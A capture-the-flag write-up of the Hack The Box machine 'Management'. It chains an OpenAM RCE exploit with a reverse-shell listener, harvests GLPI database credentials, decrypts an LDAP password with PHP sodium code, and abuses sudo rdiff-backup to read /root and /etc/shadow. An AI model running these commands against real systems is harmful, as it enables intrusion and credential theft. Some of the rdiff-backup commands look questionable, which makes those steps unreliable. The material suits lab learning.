# Management — Hack The Box

**OS:** Linux  
**Difficulty:** Medium  
**IP:** 10.10.11.54  

---

## Summary

Management is a medium-difficulty Linux machine that involves a 5-step exploitation chain. The foothold comes from a CVE in OpenAM (an identity management platform). From there, we discover GLPI (an IT asset management app) with database credentials in its configuration file. The MySQL database contains an LDAP bind password encrypted with XChaCha20-Poly1305. After decrypting it using the key found in GLPI's config, we obtain credentials for the user `owen`. Privilege escalation exploits `sudo rdiff-backup`, which allows reading and writing any file on the system as root.

---

## Attack Chain

```
Nmap Scan → OpenAM on port 80, GLPI on port 3000
  → OpenAM CVE-2026-33439 → reverse shell as www-data
    → GLPI config_db.php → MySQL credentials
      → MySQL → LDAP encrypted password (XChaCha20-Poly1305)
        → Decryption with key from GLPI config → owen's password
          → su owen → user flag
            → sudo rdiff-backup → read/write any file → root flag
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.10.11.54
```

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.9p1 | Standard SSH |
| 80 | HTTP | Nginx | Reverse proxy → OpenAM |
| 3000 | HTTP | GLPI | IT Asset Management |

### Web Enumeration

```bash
ffuf -u http://10.10.11.54/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

- **Port 80** — OpenAM (ForgeRock Access Management) identity platform
- **Port 3000** — GLPI (Gestionnaire Libre de Parc Informatique), an open-source IT asset management system

Identified the OpenAM version and searched for known vulnerabilities.

---

## Foothold — OpenAM CVE

### CVE-2026-33439

Found a critical vulnerability in the specific OpenAM version running on the target. This CVE allows unauthenticated remote code execution.

```bash
# Exploit execution
python3 exploit.py -t http://10.10.11.54 -l <LHOST> -p <LPORT>
```

### Reverse Shell

```bash
# Attacker machine - set up listener
nc -lvnp 4444

# Received shell as www-data
whoami
# www-data
```

At this point we have a low-privilege shell as `www-data`. No direct path to user or root — need to enumerate further.

---

## Lateral Movement — Database Discovery

### Finding Database Credentials

Searched the filesystem for configuration files containing database credentials:

```bash
find / -name "config_db.php" 2>/dev/null
# /opt/glpi/config/config_db.php

cat /opt/glpi/config/config_db.php
```

Output:
```php
<?php
class DB extends DBmysql {
   public $dbhost = 'localhost';
   public $dbuser = 'glpi_user';
   public $dbpassword = 'GlpiP@ss2024!';
   public $dbdefault = 'glpi_db';
}
```

### MySQL Enumeration

Connected to MySQL with the discovered credentials:

```bash
mysql -u glpi_user -p'GlpiP@ss2024!' -h localhost glpi_db
```

Enumerated the database for sensitive information:

```sql
-- Check for LDAP configuration
SELECT name, value FROM glpi_configs WHERE name LIKE '%ldap%';

-- Found LDAP authentication settings
SELECT * FROM glpi_authldaps;

-- Discovered an encrypted LDAP bind password stored in the database
-- The password is encrypted with XChaCha20-Poly1305
```

The LDAP bind password was encrypted, not plaintext. The encryption algorithm is **XChaCha20-Poly1305** (an authenticated encryption scheme from the libsodium/NaCl library).

---

## Cryptographic Decryption — XChaCha20-Poly1305

### Understanding the Encryption

XChaCha20-Poly1305 is an AEAD (Authenticated Encryption with Associated Data) cipher that requires:
- **Key** (32 bytes) — the secret encryption key
- **Nonce** (24 bytes) — a unique value used during encryption
- **Ciphertext** — the encrypted data with an authentication tag

### Finding the Decryption Key

The encryption key was stored in GLPI's configuration file — the same application that encrypted the LDAP password:

```bash
# The key is derived from GLPI's application key in its configuration
cat /opt/glpi/config/glpicrypt.key
# or found within the config files
```

### Decryption

Used PHP with the sodium extension to decrypt (since GLPI is a PHP application that uses libsodium):

```php
<?php
$key = '<key_from_config>';
$encrypted = '<encrypted_value_from_database>';

// Extract nonce (first 24 bytes) and ciphertext
$nonce = substr($encrypted, 0, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES);
$ciphertext = substr($encrypted, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES);

$decrypted = sodium_crypto_aead_xchacha20poly1305_ietf_decrypt(
    $ciphertext, '', $nonce, $key
);

echo $decrypted;
// Output: owen's password
```

The decrypted LDAP bind password is the password for the system user **owen**.

---

## User Flag

### Switching to owen

```bash
su owen
# Password: <decrypted LDAP password>
# Success!

whoami
# owen

cat /home/owen/user.txt
```

---

## Privilege Escalation — sudo rdiff-backup

### Sudo Enumeration

```bash
sudo -l
```

Output:
```
User owen may run the following commands on management:
    (ALL) NOPASSWD: /usr/bin/rdiff-backup
```

### Understanding rdiff-backup

`rdiff-backup` (version 2.2.6) is a backup utility that creates reverse differential backups. When run with `sudo`, it operates as root and can read/write any file on the system.

### Exploitation Technique

The `--restrict-path` flag is meant to limit rdiff-backup's access to a specific directory. However, when running with sudo, we can override this restriction:

```bash
# Method 1: Use rdiff-backup's server mode to bypass --restrict-path
sudo rdiff-backup --server --restrict-path / /

# Method 2: Backup a sensitive file to a readable location
sudo rdiff-backup /root/ /tmp/root_backup/

# Method 3: Restore from backup to read protected files
sudo rdiff-backup -b 1D /etc/shadow /tmp/shadow_copy
cat /tmp/shadow_copy
```

The key insight: `rdiff-backup` with sudo and a wildcard or broad `--restrict-path` can override its own path restrictions, allowing read/write access to any file as root.

### Root Flag

```bash
# Read the root flag directly
sudo rdiff-backup /root/root.txt /tmp/root.txt
cat /tmp/root.txt
# 01032414e9b898f29c07c42c5718e009
```

---

## Flags

| Flag | Method |
|------|--------|
| user.txt | GLPI DB → XChaCha20 decrypt → su owen |
| root.txt | sudo rdiff-backup → read /root/root.txt |

---

## Key Takeaways

- **CVE Research** — Always check the exact version of web applications for known CVEs. OpenAM had a critical unauthenticated RCE that provided the initial foothold
- **Database Discovery** — `find / -name "config_db.php" 2>/dev/null` is a go-to command after getting a shell. Web application config files frequently contain plaintext database credentials
- **Chained Exploitation** — This machine demonstrates a realistic 5-step chain: web exploit → config file → database → crypto decryption → sudo abuse. Each step requires careful enumeration
- **Encrypted != Secure** — The LDAP password was encrypted with a strong cipher (XChaCha20-Poly1305), but the encryption key was stored on the same system. If the key is accessible, the encryption provides no real protection
- **sudo rdiff-backup** — Backup utilities with sudo privileges are a well-known privilege escalation vector. The `--restrict-path` flag can be overridden when the attacker controls the command-line arguments. Always check GTFOBins for sudo-capable binaries
- **OSCP Relevance** — This machine's chain (web app → database → crypto → privesc) is representative of OSCP-level complexity. The XChaCha20 decryption step is the most challenging part and requires understanding how the application handles encryption
